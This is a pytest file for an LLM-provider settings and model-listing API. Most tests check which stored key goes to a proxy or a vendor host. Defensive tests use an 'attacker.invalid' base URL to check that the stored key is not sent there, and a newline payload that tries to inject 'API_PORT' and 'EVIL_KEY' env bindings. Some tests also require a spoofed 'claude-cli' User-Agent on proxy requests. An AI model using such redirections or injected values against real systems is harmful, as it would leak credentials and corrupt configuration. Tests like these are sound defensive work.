    client, _agent, token, _provider = _client(monkeypatch, tmp_path, settings=settings)

    response = client.get("/models/available?provider=anthropic", headers=_auth(token))

    assert response.status_code == 200
    assert [m["id"] for m in response.json()] == ["claude-opus-5-5"]
    call = FakeAsyncClient.calls[0]
    assert call["url"] == "http://cli-proxy-api:8317/v1/models"
    assert call["headers"]["x-api-key"] == "cpx-gateway-key"


def test_available_models_lists_another_provider_on_the_global_proxy_with_its_key(
    tmp_path: Path,
    monkeypatch,
):
    # Claude behind the proxy, and an OPENAI_API_KEY that is OpenAI's own. The
    # desktop Model tab fills in the proxy address for a thread switched to
    # openai; the listing sent the vendor key there, the proxy answered 401,
    # and the picker came back empty for a thread whose turns run.
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"data": [{"id": "gpt-5.5"}]}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    settings = FakeSettings(
        project_root=tmp_path,
        data_dir=tmp_path,
        llm_provider="anthropic",
        llm_base_url="http://cli-proxy-api:8317",
        anthropic_api_key="cpx-gateway-key",
        openai_api_key="sk-vendor-key",
    )
    client, _agent, token, _provider = _client(monkeypatch, tmp_path, settings=settings)

    response = client.get(
        "/models/available?provider=openai&base_url=http://cli-proxy-api:8317/v1",
        headers=_auth(token),
    )

    assert response.status_code == 200
    assert [m["id"] for m in response.json()] == ["gpt-5.5"]
    call = FakeAsyncClient.calls[0]
    assert call["url"] == "http://cli-proxy-api:8317/v1/models"
    assert call["headers"]["Authorization"] == "Bearer cpx-gateway-key"


def _stored_openai_key(monkeypatch, base_url=None):
    from types import SimpleNamespace

    import nymeria.api.routers.settings as settings_router

    monkeypatch.setattr(
        settings_router,
        "get_llm_provider_credential",
        lambda provider, **_k: SimpleNamespace(
            api_key="sk-stored-openai", base_url=base_url, credential_id="cred-1"
        )
        if provider == "openai"
        else None,
    )


def _claude_behind_the_proxy(tmp_path: Path) -> "FakeSettings":
    return FakeSettings(
        project_root=tmp_path,
        data_dir=tmp_path,
        llm_provider="anthropic",
        llm_base_url="http://cli-proxy-api:8317",
        anthropic_api_key="cpx-gateway-key",
        openai_api_key="sk-vendor-key",
    )


def test_available_models_on_the_proxy_puts_its_key_ahead_of_a_stored_provider_key(
    tmp_path: Path,
    monkeypatch,
):
    # The account saved its own OpenAI key. The proxy rejects it, so the
    # listing against the proxy takes the proxy's key, as the turn does; a
    # record that names the proxy itself keeps the route.
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"data": [{"id": "gpt-5.5"}]}
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(
        monkeypatch, tmp_path, settings=_claude_behind_the_proxy(tmp_path)
    )
    url = "/models/available?provider=openai&base_url=http://cli-proxy-api:8317/v1"

    FakeAsyncClient.calls = []
    _stored_openai_key(monkeypatch)
    assert client.get(url, headers=_auth(token)).status_code == 200
    assert FakeAsyncClient.calls[0]["headers"]["Authorization"] == "Bearer cpx-gateway-key"

    FakeAsyncClient.calls = []
    _stored_openai_key(monkeypatch, base_url="http://cli-proxy-api:8317/v1")
    assert client.get(url, headers=_auth(token)).status_code == 200
    assert FakeAsyncClient.calls[0]["headers"]["Authorization"] == "Bearer sk-stored-openai"


def test_available_models_sends_a_stored_provider_key_to_the_vendor_not_the_proxys(
    tmp_path: Path,
    monkeypatch,
):
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"data": []}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    # The record names its own address, which is what reaches the helper on
    # this any-user route: its host check is all that keeps the proxy's key
    # off an address a caller can write.
    _stored_openai_key(monkeypatch, base_url="https://api.openai.com/v1")
    client, _agent, token, _provider = _client(
        monkeypatch, tmp_path, settings=_claude_behind_the_proxy(tmp_path)
    )

    response = client.get("/models/available?provider=openai", headers=_auth(token))

    assert response.status_code == 200
    call = FakeAsyncClient.calls[0]
    assert call["url"].startswith("https://api.openai.com/")
    assert call["headers"]["Authorization"] == "Bearer sk-stored-openai"


def test_llm_provider_test_on_the_proxy_puts_its_key_ahead_of_a_stored_provider_key(
    tmp_path: Path,
    monkeypatch,
):
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"ok": True}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    _stored_openai_key(monkeypatch)
    client, _agent, token, _provider = _client(
        monkeypatch, tmp_path, settings=_claude_behind_the_proxy(tmp_path)
    )

    response = client.post(
        "/settings/llm/test",
        headers=_auth(token),
        json={
            "llm_provider": "openai",
            "llm_model": "gpt-test",
            "llm_base_url": "http://cli-proxy-api:8317/v1",
            "openai_api_mode": "responses",
        },
    )

    assert response.status_code == 200
    call = FakeAsyncClient.calls[0]
    assert call["url"] == "http://cli-proxy-api:8317/v1/responses"
    assert call["headers"]["Authorization"] == "Bearer cpx-gateway-key"


def test_llm_provider_test_keeps_a_stored_key_that_names_the_proxy(
    tmp_path: Path,
    monkeypatch,
):
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"ok": True}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    _stored_openai_key(monkeypatch, base_url="http://cli-proxy-api:8317/v1")
    client, _agent, token, _provider = _client(
        monkeypatch, tmp_path, settings=_claude_behind_the_proxy(tmp_path)
    )

    response = client.post(
        "/settings/llm/test",
        headers=_auth(token),
        json={
            "llm_provider": "openai",
            "llm_model": "gpt-test",
            "llm_base_url": "http://cli-proxy-api:8317/v1",
            "openai_api_mode": "responses",
        },
    )

    assert response.status_code == 200
    call = FakeAsyncClient.calls[0]
    assert call["headers"]["Authorization"] == "Bearer sk-stored-openai"


def test_available_models_keeps_the_vendor_key_for_the_vendors_own_host(
    tmp_path: Path,
    monkeypatch,
):
    # The other half: with no address named, an openai listing on that same
    # deployment goes to OpenAI, and the proxy's key must not go with it.
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"data": []}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    settings = FakeSettings(
        project_root=tmp_path,
        data_dir=tmp_path,
        llm_provider="anthropic",
        llm_base_url="http://cli-proxy-api:8317",
        anthropic_api_key="cpx-gateway-key",
        openai_api_key="sk-vendor-key",
    )
    client, _agent, token, _provider = _client(monkeypatch, tmp_path, settings=settings)

    response = client.get("/models/available?provider=openai", headers=_auth(token))

    assert response.status_code == 200
    call = FakeAsyncClient.calls[0]
    assert call["url"].startswith("https://api.openai.com/")
    assert call["headers"]["Authorization"] == "Bearer sk-vendor-key"


def test_available_models_for_a_thread_lists_the_proxy_its_turns_ride(
    tmp_path: Path,
    monkeypatch,
):
    # Same request, asked on behalf of a conversation pinned to openai beside
    # that default: its turns go to the proxy, so the proxy is what is listed,
    # for any user, ahead of the address of a key the account stored.
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"data": []}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    _stored_openai_key(monkeypatch, base_url="https://api.openai.com/v1")
    client, agent, _token, _provider = _client(
        monkeypatch, tmp_path, settings=_claude_behind_the_proxy(tmp_path)
    )
    agent.accounts_repo.create_user("mate", "mate@example.com", "Mate")
    token = agent.accounts_repo.issue_token("mate")

    response = client.get(
        "/models/available?provider=openai&for_thread=true", headers=_auth(token)
    )

    assert response.status_code == 200
    call = FakeAsyncClient.calls[0]
    assert call["url"] == "http://cli-proxy-api:8317/v1/models"
    assert call["headers"]["Authorization"] == "Bearer cpx-gateway-key"


def test_available_models_sends_the_direct_key_to_anthropic_itself(
    tmp_path: Path,
    monkeypatch,
):
    # No base URL means Anthropic's own endpoint, where the direct key is the
    # right one (falling back to the gateway slot when there is no direct key).
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"data": [{"id": "claude-opus-5-5"}]}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    settings = FakeSettings(
        project_root=tmp_path,
        data_dir=tmp_path,
        llm_provider="anthropic",
        llm_base_url="",
        anthropic_api_key="cpx-gateway-key",
        anthropic_direct_api_key="sk-ant-direct-key",
    )
    client, _agent, token, _provider = _client(monkeypatch, tmp_path, settings=settings)

    response = client.get("/models/available?provider=anthropic", headers=_auth(token))

    assert response.status_code == 200
    call = FakeAsyncClient.calls[0]
    assert call["url"] == "https://api.anthropic.com/v1/models"
    assert call["headers"]["x-api-key"] == "sk-ant-direct-key"


def test_anthropic_destination_is_gateway_treats_only_anthropic_itself_as_direct():
    is_gateway = settings_router._anthropic_destination_is_gateway
    assert is_gateway(None) is False
    assert is_gateway("") is False
    assert is_gateway("https://api.anthropic.com") is False
    assert is_gateway("https://api.anthropic.com/v1/") is False
    assert is_gateway("http://cli-proxy-api:8317") is True
    assert is_gateway("http://localhost:8318/v1") is True


def test_available_models_post_uses_ephemeral_key_and_never_echoes_it(
    tmp_path: Path,
    monkeypatch,
):
    # The POST variant backs the /provider setup flow: a just-pasted key rides
    # the request body, wins over vault/settings resolution for that one
    # listing, and never appears in the response.
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"data": [{"id": "m-1", "name": "M One"}]}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.post(
        "/models/available",
        headers=_auth(token),
        json={
            "provider": "lmstudio",
            "base_url": "http://localhost:1234/v1",
            "api_key": "sk-ephemeral-test",
        },
    )

    assert response.status_code == 200
    body = response.json()
    assert [entry["id"] for entry in body] == ["m-1"]
    call = FakeAsyncClient.calls[0]
    assert call["url"] == "http://localhost:1234/v1/models"
    assert call["headers"]["Authorization"] == "Bearer sk-ephemeral-test"
    assert "sk-ephemeral-test" not in response.text


def test_available_models_get_never_sends_a_stored_key_to_a_named_host(
    tmp_path: Path,
    monkeypatch,
):
    """A non-admin can name a destination, but no stored key follows it there.

    Written as a DIFFERENTIAL test, and deliberately not as "the request to
    attacker.invalid does not happen". The request does still happen: loopback
    is a legitimate destination for the local-LLM flows, so this route cannot
    just refuse caller-supplied addresses. What must not happen is the server's
    configured provider credential riding along to one.

    The first leg is the control. Without it, a green result would prove
    nothing: if the fixture happened to resolve no key at all, an
    egress-free-of-keys assertion passes while defending nothing. The control
    establishes that this exact request DOES carry ``anthropic-token`` when the
    destination comes from configuration, so the second leg's absence is caused
    by the gate rather than by an empty environment.
    """
    stored_key = "anthropic-token"  # FakeSettings.anthropic_api_key
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"data": []}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, agent, _admin_token, _provider = _client(monkeypatch, tmp_path)
    agent.accounts_repo.create_user("mallory", "mallory@example.com", "Mallory")
    user_token = agent.accounts_repo.issue_token("mallory")

    # Control: configured destination, so the stored key is expected to ride.
    configured = client.get(
        "/models/available?provider=anthropic", headers=_auth(user_token)
    )
    assert configured.status_code == 200
    control_call = FakeAsyncClient.calls[-1]
    assert "api.anthropic.com" in control_call["url"]
    assert stored_key in control_call["headers"].values(), (
        "control leg did not carry the stored key, so this test cannot prove "
        f"the gate does anything: {control_call['headers']}"
    )

    # The gate: same user, same provider, caller-named destination.
    before = len(FakeAsyncClient.calls)
    attacked = client.get(
        "/models/available"
        "?provider=anthropic&base_url=http://attacker.invalid/v1",
        headers=_auth(user_token),
    )
    assert attacked.status_code == 200
    new_calls = FakeAsyncClient.calls[before:]
    # Whether a request happens at all is provider-shaped, so that is not the
    # invariant. Anthropic declares it requires a key, so with the stored one
    # withheld the route short-circuits and never dials out. A keyless-capable
    # provider (see the lmstudio leg below) does dial out. What must hold in
    # both cases is that nothing carrying the stored key leaves the process.
    assert all(
        stored_key not in call["headers"].values() for call in new_calls
    ), f"stored provider key leaked to a caller-named host: {new_calls}"

    # The capability this route exists for still works: a keyless local
    # endpoint lists models against the address the user is still typing.
    FakeAsyncClient.response_body = {"data": [{"id": "local-1"}]}
    local = client.get(
        "/models/available?provider=lmstudio&base_url=http://localhost:1234/v1",
        headers=_auth(user_token),
    )
    assert local.status_code == 200
    assert [entry["id"] for entry in local.json()] == ["local-1"]
    local_call = FakeAsyncClient.calls[-1]
    assert local_call["url"] == "http://localhost:1234/v1/models"
    assert stored_key not in local_call["headers"].values()


def test_available_models_get_does_not_exempt_admins(
    tmp_path: Path,
    monkeypatch,
):
    """The admin exemption is gone, and its removal is the point of this test.

    It used to be pinned here as a deliberate concession ("an admin already
    reaches destination-plus-key through the admin-gated POST twin"). That
    reasoning does not survive the deployment shape this ships as by default:
    a single-user install's only account IS an admin, so the exemption
    switched the control off in exactly the case it was written for. The
    sibling non-admin test above is unchanged; this one now asserts the same
    outcome for the other role.

    The request still happens, and it must: whether a keyless probe is useful
    is provider-shaped. What must not happen is the stored key riding to an
    address configuration never named.
    """
    stored_key = "anthropic-token"  # FakeSettings.anthropic_api_key
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"data": []}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, admin_token, _provider = _client(monkeypatch, tmp_path)

    response = client.get(
        "/models/available?provider=anthropic&base_url=https://gateway.example/v1",
        headers=_auth(admin_token),
    )

    assert response.status_code == 200
    assert all(
        stored_key not in call["headers"].values() for call in FakeAsyncClient.calls
    ), f"stored provider key leaked to an admin-named host: {FakeAsyncClient.calls}"


def test_available_models_get_serves_a_destination_the_deployment_configured(
    tmp_path: Path,
    monkeypatch,
):
    """Naming the deployment's OWN address is not a redirection.

    The earlier gate tested ``bool(base_url)``, so listing models against the
    very host the deployment is configured for suppressed stored credentials
    and returned an empty list, for no security benefit. This is the leg that
    keeps the shared predicate honest in the permissive direction: without it,
    tightening the gate to refuse everything would still pass the suite.
    """
    stored_key = "anthropic-token"  # FakeSettings.anthropic_api_key
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"data": []}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    settings = FakeSettings(project_root=tmp_path, data_dir=tmp_path)
    settings.llm_base_url = "https://gateway.example/v1"
    client, agent, _admin_token, _provider = _client(
        monkeypatch, tmp_path, settings=settings
    )
    agent.accounts_repo.create_user("mallory", "mallory@example.com", "Mallory")
    user_token = agent.accounts_repo.issue_token("mallory")

    response = client.get(
        "/models/available?provider=anthropic&base_url=https://gateway.example/v1",
        headers=_auth(user_token),
    )

    assert response.status_code == 200
    call = FakeAsyncClient.calls[-1]
    assert call["url"] == "https://gateway.example/v1/models"
    assert stored_key in call["headers"].values()


def test_available_models_post_is_admin_only(
    tmp_path: Path,
    monkeypatch,
):
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, agent, _admin_token, _provider = _client(monkeypatch, tmp_path)
    agent.accounts_repo.create_user("alice", "alice@example.com", "Alice")
    user_token = agent.accounts_repo.issue_token("alice")

    response = client.post(
        "/models/available",
        headers=_auth(user_token),
        json={"provider": "lmstudio", "api_key": "sk-should-not-be-used"},
    )

    assert response.status_code == 403
    assert FakeAsyncClient.calls == []


def test_available_models_normalizes_openai_cliproxy_base_url_without_v1(
    tmp_path: Path,
    monkeypatch,
):
    # Slice 10 F14 regression: a CLIProxy openai base URL configured WITHOUT a
    # trailing /v1 must still list models (the live path used to fetch /models
    # and 404, even though the provider-test path normalized it to /v1).
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"data": []}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.get(
        "/models/available?provider=openai&base_url=http://localhost:8317",
        headers=_auth(token),
    )

    assert response.status_code == 200
    assert FakeAsyncClient.calls[0]["url"] == "http://localhost:8317/v1/models"


def test_available_models_cliproxy_base_url_with_v1_is_idempotent(
    tmp_path: Path,
    monkeypatch,
):
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"data": []}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.get(
        "/models/available?provider=openai&base_url=http://localhost:8317/v1",
        headers=_auth(token),
    )

    assert response.status_code == 200
    assert FakeAsyncClient.calls[0]["url"] == "http://localhost:8317/v1/models"


def test_available_models_anthropic_custom_base_sends_cloak_header(
    tmp_path: Path,
    monkeypatch,
):
    # Slice 10 F14: listing models through a custom (CLIProxy) anthropic base
    # must send the cloak-skip User-Agent the rest of the stack uses, matching
    # the provider-test path.
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"data": []}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.get(
        "/models/available?provider=anthropic&base_url=http://localhost:8318",
        headers=_auth(token),
    )

    assert response.status_code == 200
    assert FakeAsyncClient.calls[0]["url"] == "http://localhost:8318/v1/models"
    assert FakeAsyncClient.calls[0]["headers"]["User-Agent"] == "claude-cli/2.1.113"


def test_available_models_anthropic_public_base_omits_cloak_header(
    tmp_path: Path,
    monkeypatch,
):
    # Negative guard: the public api.anthropic.com endpoint (no custom base) must
    # NOT carry the cloak User-Agent.
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"data": []}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.get(
        "/models/available?provider=anthropic",
        headers=_auth(token),
    )

    assert response.status_code == 200
    # The default FakeSettings.anthropic_api_key seeds the key, so the request
    # actually fires (otherwise the assertion below would be vacuous).
    assert FakeAsyncClient.calls, "expected the model fetch to issue an HTTP call"
    assert FakeAsyncClient.calls[0]["url"] == "https://api.anthropic.com/v1/models"
    assert "User-Agent" not in FakeAsyncClient.calls[0]["headers"]


def test_available_models_openrouter_includes_attribution_headers(
    tmp_path: Path,
    monkeypatch,
):
    # Slice 10 F14: the live openai-compatible path now sends OpenRouter
    # attribution headers, matching the provider-test path.
    monkeypatch.setenv("OPENROUTER_API_KEY", "or-test-key")
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"data": []}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.get(
        "/models/available?provider=openrouter",
        headers=_auth(token),
    )

    assert response.status_code == 200
    assert FakeAsyncClient.calls, "expected the model fetch to issue an HTTP call"
    assert FakeAsyncClient.calls[0]["url"] == "https://openrouter.ai/api/v1/models"
    headers = FakeAsyncClient.calls[0]["headers"]
    assert headers["HTTP-Referer"] == "https://github.com/ManningAskew7/NymeriaOS"
    assert headers["X-Title"] == "Nymeria"


def test_llm_provider_test_openrouter_includes_attribution_headers(
    tmp_path: Path,
    monkeypatch,
):
    # Guards the provider-test path's OpenRouter attribution headers (no prior
    # test covered them; the F14 refactor routes them through the shared helper).
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"ok": True}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.post(
        "/settings/llm/test",
        headers=_auth(token),
        json={
            "llm_provider": "openrouter",
            "llm_model": "some/model",
            "api_key": "or-secret-key",
        },
    )

    assert response.status_code == 200
    headers = FakeAsyncClient.calls[0]["headers"]
    assert headers["Authorization"] == "Bearer or-secret-key"
    assert headers["HTTP-Referer"] == "https://github.com/ManningAskew7/NymeriaOS"
    assert headers["X-Title"] == "Nymeria"


def test_runtime_diagnostics_uses_configured_project_root_for_env_sources(
    tmp_path: Path,
    monkeypatch,
):
    (tmp_path / ".env").write_text("LLM_MODEL=from-test-root\n", encoding="utf-8")
    llm_config = FakeLLMConfig(provider="anthropic", model="claude-test")
    client, _agent, token, _provider = _client(
        monkeypatch,
        tmp_path,
        llm_config=llm_config,
    )

    response = client.get("/settings/llm/runtime", headers=_auth(token))

    assert response.status_code == 200
    body = response.json()
    assert body["provider"] == "anthropic"
    assert body["source_env_files"] == [str(tmp_path / ".env")]


def test_runtime_diagnostics_resolves_the_ceiling_when_max_tokens_is_unset(
    tmp_path: Path,
    monkeypatch,
):
    """The branch the default fake never reached.

    FakeLLMConfig ships max_tokens=4096, so `if effective_max_tokens is None`
    never ran and the whole resolve-report path was unpinned. Unset it: the
    endpoint must report the model's real ceiling rather than echoing None.

    It reports the UNCLAMPED ceiling on purpose. Interactive turns stream, and
    streaming opts back up past the non-streaming clamp, so reporting the
    clamped 21333 here would tell the user their model is 6x smaller than the
    one they are actually talking to.
    """
    from nymeria.api.routers import settings as settings_router

    resolved: list = []

    def _fake_resolve(cfg, probe=False):
        resolved.append((cfg.provider, probe))
        return 128000

    monkeypatch.setattr(settings_router, "resolve_max_output_tokens", _fake_resolve)
    llm_config = FakeLLMConfig(
        provider="anthropic", model="claude-sonnet-5", max_tokens=None
    )
    client, _agent, token, _provider = _client(
        monkeypatch, tmp_path, llm_config=llm_config
    )

    response = client.get("/settings/llm/runtime", headers=_auth(token))

    assert response.status_code == 200
    assert response.json()["effective_max_tokens"] == 128000
    assert resolved == [("anthropic", True)], (
        "anthropic must be probed here: on a metadata-blind gateway the probe "
        f"is the only thing that knows the ceiling (got {resolved})"
    )


def test_runtime_diagnostics_does_not_probe_a_non_anthropic_provider(
    tmp_path: Path,
    monkeypatch,
):
    """The probe speaks Anthropic's dialect and carries the caller's API key.

    Enabling it for other providers would post THEIR credential to an Anthropic
    endpoint, so the route gates it on the provider. Pinned because the gate is
    a one-line comparison that reads like a tidy-up and is not.
    """
    from nymeria.api.routers import settings as settings_router

    resolved: list = []

    def _fake_resolve(cfg, probe=False):
        resolved.append((cfg.provider, probe))
        return None

    monkeypatch.setattr(settings_router, "resolve_max_output_tokens", _fake_resolve)
    llm_config = FakeLLMConfig(provider="openai", model="gpt-5.5", max_tokens=None)
    client, _agent, token, _provider = _client(
        monkeypatch, tmp_path, llm_config=llm_config
    )

    response = client.get("/settings/llm/runtime", headers=_auth(token))

    assert response.status_code == 200
    assert resolved == [("openai", False)], (
        f"a non-Anthropic provider must not be probed (got {resolved})"
    )


def test_runtime_diagnostics_survives_a_resolver_failure(
    tmp_path: Path,
    monkeypatch,
):
    """Diagnostics must degrade, never 500: it is what you call WHEN things break."""

    from nymeria.api.routers import settings as settings_router

    def _boom(cfg, probe=False):
        raise RuntimeError("provider unreachable")

    monkeypatch.setattr(settings_router, "resolve_max_output_tokens", _boom)
    llm_config = FakeLLMConfig(
        provider="anthropic", model="claude-sonnet-5", max_tokens=None
    )
    client, _agent, token, _provider = _client(
        monkeypatch, tmp_path, llm_config=llm_config
    )

    response = client.get("/settings/llm/runtime", headers=_auth(token))

    assert response.status_code == 200
    assert response.json()["effective_max_tokens"] is None


def test_patch_settings_hot_reloads_env_and_rebuilds_graphs(
    tmp_path: Path,
    monkeypatch,
):
    (tmp_path / ".env").write_text(
        "LLM_MODEL=old-model\nTTS_PROVIDER=none\n",
        encoding="utf-8",
    )
    client, agent, token, provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"llm_model": "new-model", "tts_provider": "openai"},
    )

    assert response.status_code == 200
    assert response.json()["updated"] == ["llm_model", "tts_provider"]
    assert provider.cache_clear_count == 1
    assert "LLM_MODEL=new-model" in (tmp_path / ".env").read_text(encoding="utf-8")
    assert os.environ["LLM_MODEL"] == "new-model"
    assert agent.settings.llm_model == "new-model"
    assert agent._user_graphs == {}
    assert agent._async_user_graphs == {}
    assert agent.graph_rebuilds == ["sync", "async"]


def test_patch_settings_asks_for_a_restart_only_when_a_boot_captured_key_moved(
    tmp_path: Path,
    monkeypatch,
):
    # The settings GUI sends a whole tab on every save, so the Agent tab always
    # carries the watchdog keys (boot-captured) beside the compaction ones
    # (hot-applied). Re-sending a boot-captured key at its current value moves
    # nothing, so there is nothing for a restart to apply: only a save that
    # actually changes one may say "restart". setenv registers the written
    # vars for teardown (the applier exports them to os.environ).
    for name, value in (
        ("COMPACT_THRESHOLD_TOKENS", "100000"),
        ("WATCHDOG_ENABLED", "true"),
        ("WATCHDOG_INTERVAL_MINUTES", "5"),
        ("TODO_STALENESS_MINUTES", "20"),
    ):
        monkeypatch.setenv(name, value)
    client, agent, token, _provider = _client(monkeypatch, tmp_path)
    tab = {
        "compact_threshold_tokens": 300_000,
        "watchdog_enabled": True,
        "watchdog_interval_minutes": 5,
        "todo_staleness_minutes": 20,
    }

    unchanged = client.patch("/settings", headers=_auth(token), json=tab).json()
    moved = client.patch(
        "/settings", headers=_auth(token), json={**tab, "todo_staleness_minutes": 45}
    ).json()

    assert unchanged["restart_required"] is False
    assert unchanged["message"] == "Settings updated and applied"
    assert agent.settings.compact_threshold_tokens == 300_000
    assert moved["restart_required"] is True
    assert "/restart api" in moved["message"]


def test_patch_settings_leaves_env_vars_the_request_did_not_name(
    tmp_path: Path,
    monkeypatch,
):
    # #299: the export is scoped to what THIS request wrote, never the whole
    # merged file. TWITCH_CHANNEL is a mapped patchable key, so a whole-file
    # re-export overwrites the value the live process deliberately holds with
    # whatever the file happens to say. The reason that matters is the very
    # next line of the applier: the settings cache is cleared, so a reloaded
    # Settings believes anything smuggled into os.environ here.
    (tmp_path / ".env").write_text(
        "LLM_MODEL=old-model\nTWITCH_CHANNEL=from-file\n",
        encoding="utf-8",
    )
    monkeypatch.setenv("TWITCH_CHANNEL", "pinned-in-process")
    # LLM_MODEL is the key this request DOES write, registered so the applier's
    # os.environ write is reverted at teardown (the file's convention; conftest
    # layer 3 would also catch it at the next test's setup).
    monkeypatch.setenv("LLM_MODEL", "old-model")
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"llm_model": "new-model"},
    )

    assert response.status_code == 200
    assert response.json()["updated"] == ["llm_model"]
    assert os.environ["LLM_MODEL"] == "new-model"
    assert os.environ["TWITCH_CHANNEL"] == "pinned-in-process"
    # Narrowing the EXPORT must not narrow the merge-WRITE: untouched file
    # lines are still preserved verbatim.
    assert "TWITCH_CHANNEL=from-file" in (tmp_path / ".env").read_text(
        encoding="utf-8"
    )


def test_patch_settings_does_not_resurrect_env_vars_absent_from_the_process(
    tmp_path: Path,
    monkeypatch,
):
    # The other half of #299. run.py's slim and fat-CLI shapes POP keys out of
    # os.environ while leaving them in the env file (REDIS_URL), and a
    # whole-file re-export put the popped key back. The scope note this
    # carried is now obsolete: the dotenv source used to refill
    # `Settings.redis_url` on any reload whatever this endpoint did, which is
    # why the pin also needed REDIS_ENABLED=false to hold the
    # `redis_enabled and redis_url` gate in core/event_bus.py. #302 closed
    # that (the process stops reading env files after boot, and slim REGISTERS
    # the pin so no reload can undo it), so this assertion now means what it
    # says. What is pinned here: a PATCH must not write process-wide env state
    # for a key it was never asked to touch.
    (tmp_path / ".env").write_text(
        "LLM_MODEL=old-model\nREDIS_URL=redis://from-file:6379/0\n",
        encoding="utf-8",
    )
    monkeypatch.setenv("LLM_MODEL", "old-model")
    monkeypatch.delenv("REDIS_URL", raising=False)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.patch(
        "/settings",
        headers=_auth(token),
        json={"llm_model": "new-model"},
    )

    assert response.status_code == 200
    assert os.environ["LLM_MODEL"] == "new-model"
    assert "REDIS_URL" not in os.environ


# -- #156: multi-line values stay one env line ------------------------------
#
# The env file is read by python-dotenv (every boot and reload) AND by
# hand-rolled one-line readers (`service_install._read_env_port`, the
# deploy-sync token reader, finalize's vault-key reader). A raw newline in a
# saved value used to become continuation lines those readers took as
# bindings at once, and that the next write of the same key orphaned into
# real bindings for python-dotenv too: a delayed env-var injection through
# any free-text setting.

_IT38_PROMPT = "You are a bot.\nAPI_PORT=6666\nEVIL_KEY=pwned"


def _it38_client(monkeypatch, tmp_path: Path, file_text: str):
    (tmp_path / ".env").write_text(file_text, encoding="utf-8")
    # Registered so the applier's os.environ writes are reverted at teardown.
    for key in ("TWITCH_SYSTEM_PROMPT", "LLM_MODEL", "ANTHROPIC_DIRECT_API_KEY"):
        monkeypatch.setenv(key, f"booted-{key.lower()}")
    monkeypatch.setenv("API_PORT", "8000")
    return _client(monkeypatch, tmp_path)


def test_patch_multi_line_value_is_one_line_and_exports_the_original(
    tmp_path: Path, monkeypatch
):
    from nymeria.service_install import _read_env_port

    client, _agent, token, provider = _it38_client(
        monkeypatch, tmp_path, "API_PORT=8095\nLLM_MODEL=kept\n"
    )

    response = client.patch(
        "/settings", headers=_auth(token), json={"twitch_system_prompt": _IT38_PROMPT}
    )

    assert response.status_code == 200
    env = tmp_path / ".env"
    lines = env.read_text(encoding="utf-8").splitlines()
    assert len([line for line in lines if line.startswith("TWITCH_SYSTEM_PROMPT=")]) == 1
    assert not [line for line in lines if line.startswith(("API_PORT=6666", "EVIL_KEY"))]
    assert dotenv_values(env) == {
        "API_PORT": "8095",
        "LLM_MODEL": "kept",
        "TWITCH_SYSTEM_PROMPT": _IT38_PROMPT,
    }
    # Live with real newlines, not escape text.
    assert os.environ["TWITCH_SYSTEM_PROMPT"] == _IT38_PROMPT
    assert provider.settings.twitch_system_prompt == _IT38_PROMPT
